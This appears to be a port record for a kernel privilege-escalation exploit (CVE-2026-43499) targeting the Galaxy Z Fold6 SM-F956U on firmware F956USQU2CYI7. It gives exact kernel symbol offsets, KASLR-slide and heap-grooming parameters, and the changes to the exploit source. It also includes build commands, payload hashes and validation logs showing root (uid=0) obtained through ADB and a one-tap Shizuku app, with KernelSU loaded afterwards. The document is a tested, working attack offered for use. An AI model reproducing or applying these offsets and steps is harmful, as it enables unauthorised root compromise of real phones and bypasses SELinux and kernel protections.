# Galaxy Z Fold6 SM-F956U / F956USQU2CYI7 port record

This record contains the exact offline inputs, derived offsets and hardware
validation results for profile `q6q-F956USQU2CYI7` (Galaxy Z Fold6, US, Android
16 / One UI 8.0, kernel 6.1.128). The profile is **device-tested** for
temporary in-memory root through both the ADB-shell route and the app-domain
Shizuku route, including `ksud`-based KernelSU late-load and a working `su`
(`uid=0`, `u:r:ksu:s0`).

All firmware-dependent constants live in
`src/targets/q6q-F956USQU2CYI7/target.h` and the 32-row checked-in P0 table in
`src/targets/q6q-F956USQU2CYI7/p0_fingerprint.h`.

## Firmware identity

```text
model: SM-F956U
product / device: q6qsqw / q6q
region / multi-CSC: GCF
AP/PDA: F956USQU2CYI7
Android: 16 (SDK 36), One UI 8.0 (80000)
build: BP2A.250605.031.A3.F956USQU2CYI7
fingerprint: samsung/q6qsqw/q6q:16/BP2A.250605.031.A3/F956USQU2CYI7:user/release-keys
kernel release: 6.1.128-android14-11-31998796-abF956USQU2CYI7
vermagic: 6.1.128-android14-11-31998796-abF956USQU2CYI7 SMP preempt mod_unload modversions aarch64
kernel build: #1 SMP PREEMPT Thu Sep 11 2025
security patch: 2025-09-01
ABI: arm64-v8a
page size: 4096
boot state at validation: verifiedbootstate=green, flash_locked=1, warranty_bit=0
```

Relevant kernel configuration: `CONFIG_MODVERSIONS=y`,
`CONFIG_TRIM_UNUSED_KSYMS=y`, `CONFIG_MODULE_FORCE_LOAD` not set,
`CONFIG_MODULE_SIG=y`, `CONFIG_MODULE_SIG_PROTECT=y`, `CFI_CLANG=y`,
`ARM64_PTR_AUTH(_KERNEL)=y`, `DEBUG_INFO_BTF=y`, `KALLSYMS_ALL=y`,
`SLAB_FREELIST_HARDENED=y`, `PANIC_ON_OOPS=y`, `PANIC_TIMEOUT=-1`.
Retained symbols and BTF were recovered from the firmware `boot.img` / raw
`Image`; boot image SHA-256 was
`C99004D7361CFC124640300FEE463C9FDC58F313F489B8B4CCF2AD352E1202D5`
(100,663,296 B), extracted raw Image 36,956,672 B, BTF 5,858,785 B.

## Required target offsets

`KIMAGE_TEXT_BASE = 0xffffffc008000000`, `P0_PAGE_OFFSET = 0xffffff8000000000`,
`P0_PHYS_OFFSET = 0x80000000`, `P0_KERNEL_PHYS_LOAD = 0xa8000000`,
`DIRECT_MAP_BASE = 0xffffff8000000000`, `DIRECT_MAP_END = 0xffffff9000000000`,
`VMEMMAP_START = 0xfffffffe00000000`.

| Macro | Exact derivation | Offset |
| --- | --- | ---: |
| `ASHMEM_MISC_FOPS_OFF` | `ashmem_miscs + offsetof(miscdevice, fops)` | `0x022bfbf0` |
| `ASHMEM_FOPS_OFF` | `ashmem_fops` | `0x0134e7b0` |
| `ASHMEM_IOCTL_OFF` | `ashmem_ioctl` | `0x00cd9b54` |
| `ASHMEM_COMPAT_IOCTL_OFF` | `compat_ashmem_ioctl` | `0x00cda48c` |
| `ASHMEM_MMAP_OFF` | `ashmem_mmap` | `0x00cda4e4` |
| `ASHMEM_OPEN_OFF` | `ashmem_open` | `0x00cda710` |
| `ASHMEM_RELEASE_OFF` | `ashmem_release` | `0x00cda798` |
| `ASHMEM_SHOW_FDINFO_OFF` | `ashmem_show_fdinfo` | `0x00cda8b8` |
| `CONFIGFS_READ_ITER_OFF` | `configfs_read_iter` | `0x0046dfb8` |
| `CONFIGFS_BIN_WRITE_ITER_OFF` | `configfs_bin_write_iter` | `0x0046e4e8` |
| `COPY_SPLICE_READ_OFF` | `generic_file_splice_read` | `0x003ec2c8` |
| `NOOP_LLSEEK_OFF` | `noop_llseek` | `0x0039e518` |
| `INIT_TASK_OFF` | `init_task` | `0x0215f8c0` |
| `ROOT_TASK_GROUP_OFF` | `root_task_group` | `0x0234cd80` |
| `SELINUX_ENFORCING_OFF` | `selinux_state.enforcing` | `0x02421460` |
| `KMALLOC_CACHES_OFF` | `kmalloc_caches` | `0x016c0938` |
| `ANON_PIPE_BUF_OPS_OFF` | `anon_pipe_buf_ops` | `0x011a6bd0` |
| `CALL_USERMODEHELPER_EXEC_WORK_OFF` | `call_usermodehelper_exec_work` | `0x000d308c` |
| `SYSTEM_UNBOUND_WQ_OFF` | `system_unbound_wq` | `0x0214ae60` |
| `SLIDE_TRACEFS_WORKER_CALLER_OFF` | instruction after `worker_thread -> bl schedule` | `0x000da848` |
| `SLIDE_NFULNL_LOGGER_NAME_OFF` | `"nfnetlink_log"` referenced by `nfulnl_logger.name` | `0x0160b70f` |
| `SLIDE_NFULNL_LOGGER_OBJECT_OFF` | `nfulnl_logger` | `0x02152a20` |
| `SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF` | `random_table[]` `boot_id` data pointer | `0x0227ab38` |
| `SLIDE_SYSCTL_BOOTID_OFF` | `sysctl_bootid` | `0x024c35a8` |

BTF/ELF structural checks: `SLIDE_TRACEFS_EVENT_ID = 106`
(`__TRACE_LAST_TYPE` 20 + zero-based event index 86),
`SLIDE_PSELECT_WORD_SHIFT = 3`, `MM_STRUCT_SZ = 0x400`, `MM_ORDER = 3`,
compact `rt_mutex_waiter` layout size `0x58`
(`pi_tree_entry=0x18`, `task=0x30`, `lock=0x38`, `wake_state=0x40`,
`prio=0x44`, `deadline=0x48`, `ww_ctx=0x50`), `file_operations` = `0x110`,
`struct page`/slab = `0x40`, `miscdevice.fops` = `0x10`,
`P0_ORACLE_GATE_PAGE_OFF = 0x0e80`, `P0_ORACLE_GATE_OBJECT_INDEX = 1`,
`P0_ORACLE_PROBE_OFFSET = 0x1f0000`, `PIPE_BUFFER_SLOTS = 32`.

## Exploit profile parameters

The full compile-time parameter set is `src/targets/q6q-F956USQU2CYI7/target.h`.
The hardware-validated production profile (`APP_PAYLOAD=1`) uses:

```text
BUILD_VARIANT_LABEL              q6q-F956USQU2CYI7-app-rel1
KERNELSNITCH_MTE_ENABLED         1
KERNELSNITCH_FUTEX_HASH_SIZE     2048
KERNELSNITCH_COLLISION_CONFIRMATIONS 3
KSNITCH_COLLISIONS               5
SLIDE_MAX_ATTEMPTS               32
SLIDE_P0_OFFSET_CANDIDATES       0x000000..0x1f0000 step 0x10000 (32 rows)
APP_SLIDE_FRESH_PAGE_ATTEMPTS    8
APP_SLIDE_KERNEL_PAGE_SEARCH_BATCHES 16
APP_FOPS_FRESH_PAGE_ATTEMPTS     8
APP_FOPS_KERNEL_PAGE_SEARCH_BATCHES 16
SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS 8
FOPS_KERNEL_PAGE_SETUP_ATTEMPTS  8
APP_SLIDE_RECLAIM_SENDS          256
APP_SLIDE_RECLAIM_SNDBUF         16777216
SKB_RECLAIM_SENDS                256
APP_SLIDE_MIN/MAX_OBJECT_INDEX   0 / 31
APP_FOPS_MIN_OBJECT_INDEX        0
APP_MM_LATE_DRAIN_TRIGGERS       32
SKB_DATA_DELTA                   -0x1000
APP_DEFAULT_FAST_KSNITCH         1
APP_PHYS_P0_ORACLE               1
APP_LOG_DURABLE                  1
APP_REQUIRE_FRESH_P0_SESSION     1
APP_P0_FINGERPRINT_INVERSE_SLIDE 1
APP_TRACEFS_KASLR_DIRECT         1
APP_KERNEL_PAGE_KSNITCH_IDENTITY_END 0xffffff9000000000
APP_RECLAIM_MAX_DIRECT_BASE      0xffffff9000000000
APP_FOPS_DATA_ALIAS_DIAG_ONLY    1
APP_FOPS_REUSE_VERIFIED_PAGE     1
APP_PRODUCTION_SLOT_PI_RIGHT     0
APP_PRODUCTION_SLOT_PROVEN_LEFT  1
APP_PRODUCTION_SLOT_FULL_FOPS_GEOMETRY 1
APP_PRODUCTION_STACK_PI_RIGHT_ONLY 1
APP_FOPS_DEFER_ALIAS_READBACK    1
APP_FOPS_SKIP_PROBE_RESTORE      1
APP_FOPS_GATE_VERIFY_ATTEMPTS    1
APP_P0_REFRESH_ORACLE_EACH_FRESH_PAGE 1
APP_FOPS_TABLE_MIRROR_OFF        0x1e80
SLIDE_WAITER_WAKE_STATE          0
SLIDE_LOCK_OWNER_VALUE           1
SLIDE_USE_FAKE_TASK              1
COMPACT_RT_MUTEX_WAITER          1
SLIDE_PSELECT_WORD_SHIFT         3
SLIDE_REQUEUE_ARM_USEC           40000
SLIDE_WAIT_NSEC                  2000000000
ROUTE_WAIT_SECONDS               8
PSELECT_ENTER_DELAY_USEC         50000
SLIDE_PSELECT_TIMEOUT_NSEC       500000000
SLIDE_KSNITCH_APPENDED_FUTEXES   2048
SLIDE_KSNITCH_REPEAT_MEASUREMENT 64
SLIDE_KSNITCH_AVERAGE            8
SLIDE_SYNC_PSELECT_SYSCALL       1
SLIDE_GUARD_PSELECT_SYSCALL      1
SLIDE_PSELECT_READY_TIMEOUT_USEC 20000
SLIDE_PSELECT_RECHECK_TIMEOUT_USEC 20000
SLIDE_PSELECT_WCHAN_CONFIRMATIONS 3
SLIDE_PSELECT_RETRIES            1
APP_ACCEPT_SCHED_TRIGGER         1
APP_PSELECT_POST_GUARD_AGE_CHECK 1
APP_FOPS_PSELECT_DELAY_USEC      50000
APP_PSELECT_TRIGGER_MAX_AGE_USEC 150000
APP_CONSUMER_DEADLINE_SPIN       1
APP_PSELECT_TRIGGER_MAX_AGE_RELAXED_USEC 450000
APP_ACCEPT_REQUIRE_WINDOW        1
APP_FOPS_ORACLE_TRIGGER_ATTEMPTS 1
APP_MODPROBE_HIJACK              0
ROOT_UMH_PATH                    /data/local/tmp/cve-2026-43499-root
ROOT_UMH_WORK_OFF                0x6000
ROOT_UMH_DATA_OFF                0x6200
P0_ORACLE_GATE_SLOT              0
P0_ORACLE_PROBE_SLOT             1
P0_ORACLE_GATE_RESTORE_SLOT      2
P0_ORACLE_PROBE_RESTORE_SLOT     3
P0_ORACLE_PRODUCTION_SLOT        4
```

Shared exploit changes required by this profile (in `util.c`, `root.c`,
`fops.c`, `pipe.c`, `slide_app.c`, `main.c`, `su_daemon.c`):

* `MAX_RETIRED_RECLAIM_SV` raised 24 -> 128 so eight socket pairs per
  `prepare_kernel_page()` are retained across slide + fops stages instead of
  being closed and polluting the buddy allocator with 128 MB-class order-3 skb
  pages;
* `root.c` umh publish now retries (up to 20 times) around the shared
  `system_unbound_wq` pool: it waits for an empty worklist/`nr_idle > 0`,
  re-reads pwq state, rewrites fake work if `work_color` changed, checks
  `list_next == worklist` after counter writes, and rolls back on failure;
* direct-map stage-2 search widened from the 8 GiB e2s clip to the full
  64 GiB direct map (`0xffffff9000000000`) and the same bound for
  `APP_RECLAIM_MAX_DIRECT_BASE`;
* app-domain pselect route uses deadline-anchored busy wait, relaxed age guard
  (450 ms after guarded waiter confirmation), and requires a real write window
  before accepting a slot; eight fresh P0/FOPS pages cover the probabilistic
  gate landing;
* `su_daemon.c` can directly load an unembedded target `.ko` from
  `CVE43499_KSU_KO` (or the target default path) because this kernel has
  `CONFIG_TRIM_UNUSED_KSYMS=y`; q6q publishes `/data/local/tmp/kernelsu-q6q.ko`.

## Build outputs

Built with Android NDK r29 (`ANDROID_NDK_HOME=<ndk>/android-ndk-r29`):

```sh
make TARGET=q6q-F956USQU2CYI7 -j8
```

Published app payload (exact validated binary, fixed size 167,840 B):

```text
artifacts/q6q-F956USQU2CYI7/cve-2026-43499-app.so
size: 167840
SHA-256: 620e6cfea79443763b00fcf7dfea7189c0b8a93dad192b018eda34827af413dd
```

The bootstrap helper built from the same tree (32,224 B, SHA-256
`4037457dd9044a063883d03d2f6cbc118307a8b21938bcb0f8198ba0e1c7ed8f`) was
also the helper used by the validating app. The matching KernelSU pair is:

```text
kernelsu/android14-6.1_kernelsu-q6q-F956USQU2CYI7-kdp.ko
size: 319512
SHA-256: 562782089a473ad7435301c44f07ff3395dbf170ad318b19bf91a5af73f33a62

kernelsu/ksud-q6q-F956USQU2CYI7-kdp
size: 4775312
SHA-256: ba6d0c101bae9e975a2fe985a047a1aec40c905d9e645690295f0b591651eb90
```

The module is a `v3.2.5` no-patch-text Samsung build for
`6.1.128-android14-11-31998796-abF956USQU2CYI7` with an empty `__versions`
section and retained `.symtab`/`.strtab` for KernelSU's manual relocation
loader; 202 undefined imports resolve against the target's recovered symbols.

## Hardware validation (2026-12-17)

Clean-boot prerequisites used for the successful runs: boot uptime at least
~120-150 s, `load1 < 4.0`, and the first attempt of that boot (fresh P0
session).

1. **ADB shell route (retry25 payload, first attempt on a clean boot,
   uptime ~2 min, load ~3.9)** — completed the full chain:
   `p0 fresh page result=1` -> `fops data alias gate candidate=probe-derived
   fresh=1/8 triggered=1 result=1` -> `fops data alias pipe=76 ... match=1` ->
   CFI read/write (`ret=35`) -> `root umh queued ... counters=0/0/2
   writes=1/1/1/1/1/1/1` -> `root umh result wake=1 complete=1 retval=0
   socket=1` -> `root umh scratch restore work=1/1 data=1/1` -> `pipe physrw
   ... uid=2000->0` -> `exploit completed attempt=1/1`. An independent client
   on `/data/local/tmp/temp_su.sock` returned `uid=0(root) gid=0(root)
   groups=0(root) context=u:r:kernel:s0`.
2. **App-domain Shizuku route (same exact retry25 payload embedded in the
   one-tap app, Shizuku-authorized)** — preflight waited for boot quiet window
   (`uptime >= 150 s`, `load1 < 4.0`), then launched the payload:
   `fresh page result=1`; the fifth fresh candidate landed the fops gate
   (`fops data alias gate candidate=probe-derived fresh=5/8 triggered=1
   result=1`) and every following stage passed to `exploit completed`; the
   helper reported `KernelSU control verified version=32525 flags=0x5
   uapi=2 features=0x5`, loaded
   `kernelsu-q6q.ko` (`module loaded (resolved=202)`), and finished
   `KernelSU 验证通过（uid=0）` in 120.1 s.
3. **Live system checks after the app run**: `/proc/modules` contains
   `kernelsu ... Live`; `su -v` reports `3.2.5:KernelSU`; `su -c id` reports
   `uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0`. Root remains
   per-boot/in-memory only (no boot image, partition, or bootloader change);
   a normal reboot clears it.

## Known characteristics and cautions

* The fops/P0 gate landing is probabilistic under load; the production
  profile retries 8 fresh P0 pages and 8 fresh FOPS pages. The target header
  already documents that a gate punch can land while the aliased pipe page is
  wrong (`hits=0` under load). Run on a clean boot with the phone idle
  (`load1 < 4.0`) and do not retry repeatedly on the same boot after a
  failure.
* The 6.1.128 build has `PANIC_ON_OOPS=y`, `PANIC_TIMEOUT=-1`, and read-only
  pstore for `shell`; a failed trigger can leave the device unresponsive or
  reboot it. Keep the device unlockable and use the clean-boot flow above.
* `slide`/`fops` stages require the same-process fresh P0 session
  (`requiresFreshP0Session=true` in the support feed).
* `CONFIG_TRIM_UNUSED_KSYMS=y` means plain `insmod` and stock embedded-ko
  `ksud` cannot be assumed to work; load the exact target KO with the patched
  manual-relocation helper/ksud.
